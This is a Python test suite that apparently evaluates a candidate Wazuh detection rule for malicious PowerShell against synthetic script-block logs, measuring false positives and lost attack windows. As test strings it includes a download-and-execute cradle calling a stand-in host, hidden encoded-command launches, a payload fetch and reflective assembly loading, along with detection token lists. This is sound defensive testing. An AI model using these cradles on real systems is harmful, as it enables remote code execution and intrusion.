#!/usr/bin/env python3
r"""
test_reevaluate_b2.py - Reproducible tests for ml/eval/reevaluate_b2.py.

Synthetic 4104 records only (no indexer, no lab data). Covers:
- B1 pattern read from the committed rules file, split per alternative
- candidate semantics (offensive tokens hit; -Encoding / benign cmdlets do not)
- removed / added counts by window class (attack / excluded / background)
- detection loss: an attack window flagged by B1 and not by B2 makes the candidate fail
- lost-window B1 hits whose script also runs in background are separated from the
  ones that need adjudication
- "not assessable" when B1 flags no attack window (no labels)
- manager agent 000 and duplicate archived keys are not counted
- mixed ISO-8601 timestamp shapes are all parsed (none silently dropped)
- raw _source normalization and JSONL save/re-read give the same report

Run from anywhere:   python ml/tests/test_reevaluate_b2.py
Exit code 0 = all passed. No third-party test runner needed.
"""
import importlib.util
import os
import re
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, "..", ".."))


def load(name, rel):
    spec = importlib.util.spec_from_file_location(name, os.path.join(ROOT, rel))
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


B2 = load("reevaluate_b2", "ml/eval/reevaluate_b2.py")
RULES = os.path.join(ROOT, "wazuh", "manager", "local_rules.xml")
CAND = os.path.join(ROOT, "experimental", "wazuh_rules_b2", "candidate_100050.json")

B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"


def setup():
    pattern = B2.B1.read_pattern(RULES)
    b1_rx = re.compile(pattern, re.IGNORECASE)
    _, toks = B2.load_candidate(CAND)
    return pattern, b1_rx, B2.b1_alternatives(pattern), toks


def rec(rid, t, text, agent="001", name="WIN10"):
    return {"key": ("WIN10", str(rid)), "agent_id": agent, "agent_name": name,
            "event_time": t, "text": text}


def attacks_csv(rows):
    f = tempfile.NamedTemporaryFile("w", suffix=".csv", delete=False, encoding="utf-8")
    f.write("attack_id,technique_id,target_host,start_utc,end_utc,status,cleanup_end_utc,excluded_until_utc\n")
    for r in rows:
        f.write(",".join(r) + "\n")
    f.close()
    att, _ = B2.load_labels([f.name])
    os.unlink(f.name)
    return att


ATT = [("a1", "T1059.001", "WIN10", "2026-11-23T11:00:00Z", "2026-11-23T11:01:00Z",
        "executed", "2026-11-23T11:01:00Z", "2026-11-23T11:20:00Z")]


def scenario():
    return [
        rec(1, "2026-11-23T10:00:10Z", "Get-Date | Out-File -Encoding utf8 C:\\Temp\\x.txt"),   # B1 via -enc
        rec(2, "2026-11-23T10:01:00Z", "Invoke-WebRequest -Uri https://example.com -UseBasicParsing"),
        rec(3, "2026-11-23T10:05:00Z", "$b=[Convert]::FromBase64String($s)"),                  # B2 only
        rec(4, "2026-11-23T11:00:30Z", f"powershell.exe -NoProfile -EncodedCommand {B64}"),     # attack
        rec(5, "2026-11-23T11:10:00Z", "Invoke-RestMethod -Uri https://api.example.com"),       # excluded tail
        rec(6, "2026-11-23T10:02:00Z", "Write-Output 'hello'"),                                  # nothing
        rec(4, "2026-11-23T11:00:30Z", f"powershell.exe -NoProfile -EncodedCommand {B64}"),     # duplicate key
        rec(99, "2026-11-23T10:03:00Z", "Invoke-WebRequest x", agent="000", name="ubuntu"),     # manager
    ]


def test_b1_pattern_and_candidate_load():
    pattern, _, alts, toks = setup()
    assert [n for n, _ in alts] == ["Invoke-RestMethod", "Invoke-WebRequest", "Compress-Archive",
                                    "Net.WebClient", "DownloadString", "EncodedCommand", "-enc"], alts
    assert len(toks) >= 5


def test_candidate_semantics():
    _, _, _, toks = setup()

    def hits(t):
        return [n for n, rx in toks if rx.search(t)]

    for t in ("Out-File -Encoding utf8 x.txt", "Invoke-WebRequest -Uri https://a",
              "Invoke-RestMethod https://a", "Compress-Archive -Path a -DestinationPath b.zip",
              "Get-ChildItem -ErrorAction SilentlyContinue", "$AliexpressOrder = 1",
              "powershell -NonInteractive -File a.ps1"):
        assert hits(t) == [], (t, hits(t))
    assert "EncodedCommand" in hits(f"powershell -NoProfile -EncodedCommand {B64}")
    assert "-nop/-NoProfile" in hits("powershell -nop -c x")
    assert "-enc+base64" in hits(f"powershell -enc {B64}")
    assert "-enc+base64" in hits(f"powershell -e {B64}")
    h = hits("IEX (New-Object Net.WebClient).DownloadString('http://x/a')")
    assert {"IEX", "Net.WebClient", "DownloadString"} <= set(h), h
    assert "-w hidden" in hits("powershell -WindowStyle Hidden -c x")
    assert "Reflection.Assembly" in hits("[System.Reflection.Assembly]::Load($b)")


def test_candidate_v02_semantics():
    _, toks = B2.load_candidate(os.path.join(ROOT, "experimental", "wazuh_rules_b2",
                                             "candidate_100050_v0.2.json"))

    def hits(t):
        return [n for n, rx in toks if rx.search(t)]

    for t in ('powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\\Users\\x\\run.ps1"',
              "throw 'Invoke-Expression cannot be used in a script'",
              'Start-Process cmd.exe -ArgumentList "/c $cmd" -WindowStyle Hidden -Wait',
              "Out-File -Encoding utf8 x.txt", "Invoke-WebRequest -Uri https://a"):
        assert hits(t) == [], (t, hits(t))
    assert "powershell -w hidden" in hits(f"powershell.exe -nop -w hidden -enc {B64}")
    assert "-enc+base64" in hits(f"powershell.exe -nop -w hidden -enc {B64}")
    assert "powershell -w hidden" in hits("Start-Process powershell -WindowStyle Hidden -ArgumentList x")
    assert {"IEX", "Net.WebClient", "DownloadString"} <= set(
        hits("IEX (New-Object Net.WebClient).DownloadString('http://x/a')"))
    assert "Invoke-Expression" in hits("Invoke-Expression $payload")


def test_scenario_counts():
    _, b1_rx, alts, toks = setup()
    rep = B2.compare(scenario(), b1_rx, alts, toks, attacks_csv(ATT), excerpt=40)
    assert rep["skipped"]["duplicate_key"] == 1 and rep["skipped"]["manager_agent_000"] == 1, rep["skipped"]
    assert rep["events_scanned"] == 6
    bg, ex, at = (rep["events_by_class"][c] for c in ("background", "excluded", "attack"))
    assert bg == {"events": 4, "b1": 2, "b2": 1, "both": 0, "removed": 2, "added": 1}, bg
    assert ex["removed"] == 1 and ex["b2"] == 0, ex
    assert at == {"events": 1, "b1": 1, "b2": 1, "both": 1, "removed": 0, "added": 0}, at
    wa = rep["windows_by_class"]["attack"]
    assert wa == {"windows": 1, "b1_flagged": 1, "b2_flagged": 1, "lost": 0, "gained": 0}, wa
    assert rep["tokens_b1"]["-enc"]["background"] == 1        # the -Encoding false positive
    assert rep["tokens_b2"]["FromBase64String"]["background"] == 1
    assert rep["samples"]["removed_background"][0]["excerpt"].startswith("Get-Date")
    v = rep["verdict"]
    assert v["assessable"] and v["no_attack_window_lost"] and v["reduces_background"]
    assert v["acceptable_on_range"]


def test_detection_loss_fails():
    _, b1_rx, alts, toks = setup()
    recs = [rec(1, "2026-11-23T10:00:10Z", "Out-File -Encoding utf8 a"),
            rec(2, "2026-11-23T11:00:20Z", "Invoke-WebRequest -Uri http://10.0.0.5/payload")]
    rep = B2.compare(recs, b1_rx, alts, toks, attacks_csv(ATT))
    assert rep["windows_by_class"]["attack"]["lost"] == 1
    assert rep["lost_attack_windows"][0]["window"] == "2026-11-23T11:00:00Z"
    assert rep["lost_attack_windows"][0]["b1_tokens"] == ["Invoke-WebRequest"]
    assert len(rep["samples"]["lost_attack_events"]) == 1
    v = rep["verdict"]
    assert v["assessable"] and not v["no_attack_window_lost"] and not v["acceptable_on_range"]


def test_lost_window_explained_by_background():
    _, b1_rx, alts, toks = setup()
    gen = "function A-Web { Invoke-WebRequest -Uri $u -UseBasicParsing }"
    recs = [rec(1, "2026-11-23T10:00:10Z", gen),                       # background generator run
            rec(2, "2026-11-23T11:00:20Z", "  " + gen.replace(" ", "  ")),   # same text in attack window
            rec(3, "2026-11-23T11:00:40Z", "Out-File -Encoding utf8 reg.csv")]  # operator helper
    rep = B2.compare(recs, b1_rx, alts, toks, attacks_csv(ATT))
    lw = rep["lost_attack_windows"][0]
    assert lw["b1_events"] == 2 and lw["b1_events_seen_in_background"] == 1, lw
    assert rep["verdict"]["lost_windows_needing_adjudication"] == 1
    un = rep["samples"]["lost_unexplained_b1_events"]
    assert [e["key"][1] for e in un] == ["3"], un
    assert not rep["verdict"]["acceptable_on_range"]          # verdict stays strict


def test_not_assessable_without_labels():
    _, b1_rx, alts, toks = setup()
    rep = B2.compare(scenario(), b1_rx, alts, toks, None)
    assert rep["windows_by_class"]["attack"]["windows"] == 0
    assert not rep["verdict"]["assessable"] and not rep["verdict"]["acceptable_on_range"]


def test_empty_input():
    _, b1_rx, alts, toks = setup()
    rep = B2.compare([], b1_rx, alts, toks, None)
    assert rep["events_scanned"] == 0 and not rep["verdict"]["acceptable_on_range"]


def test_mixed_timestamp_shapes_are_all_parsed():
    _, b1_rx, alts, toks = setup()
    recs = [rec(1, "2026-11-23T10:00:10Z", "Out-File -Encoding utf8 a"),
            rec(2, "2026-11-23T10:00:11.2850892Z", "Invoke-WebRequest x"),
            rec(3, "2026-11-23T10:00:12.619699+0000", "Compress-Archive a b")]
    rep = B2.compare(recs, b1_rx, alts, toks, None)
    assert "invalid_event_time" not in rep["skipped"], rep["skipped"]
    assert rep["events_scanned"] == 3


def test_normalize_and_jsonl_roundtrip():
    src = {"timestamp": "2026-11-23T10:00:11.000Z", "agent": {"id": "001", "name": "WIN10"},
           "data": {"win": {"system": {"eventID": " 4104 ", "computer": "WIN10", "eventRecordID": 44226,
                                       "systemTime": "2026-11-23T10:00:10.5Z"},
                            "eventdata": {"scriptBlockText": "Invoke-WebRequest x"}}}}
    r = B2.normalize(src)
    assert r["key"] == ("WIN10", "44226") and r["event_time"] == "2026-11-23T10:00:10.5Z", r
    assert B2.normalize({"data": {"win": {"system": {"eventID": "4103"}}}}) is None

    _, b1_rx, alts, toks = setup()
    recs = scenario()
    path = os.path.join(tempfile.mkdtemp(), "ev.jsonl")
    B2.save_jsonl(recs, path)
    back = B2.read_jsonl(path)
    a = B2.compare(recs, b1_rx, alts, toks, attacks_csv(ATT))
    b = B2.compare(back, b1_rx, alts, toks, attacks_csv(ATT))
    assert a == b


TESTS = [v for k, v in sorted(globals().items()) if k.startswith("test_")]

if __name__ == "__main__":
    failed = 0
    for t in TESTS:
        try:
            t()
            print(f"PASS {t.__name__}")
        except AssertionError as e:
            failed += 1
            print(f"FAIL {t.__name__}: {e}")
        except Exception as e:  # noqa: BLE001
            failed += 1
            print(f"ERROR {t.__name__}: {type(e).__name__}: {e}")
    print(f"\n{len(TESTS) - failed}/{len(TESTS)} passed")
    sys.exit(1 if failed else 0)
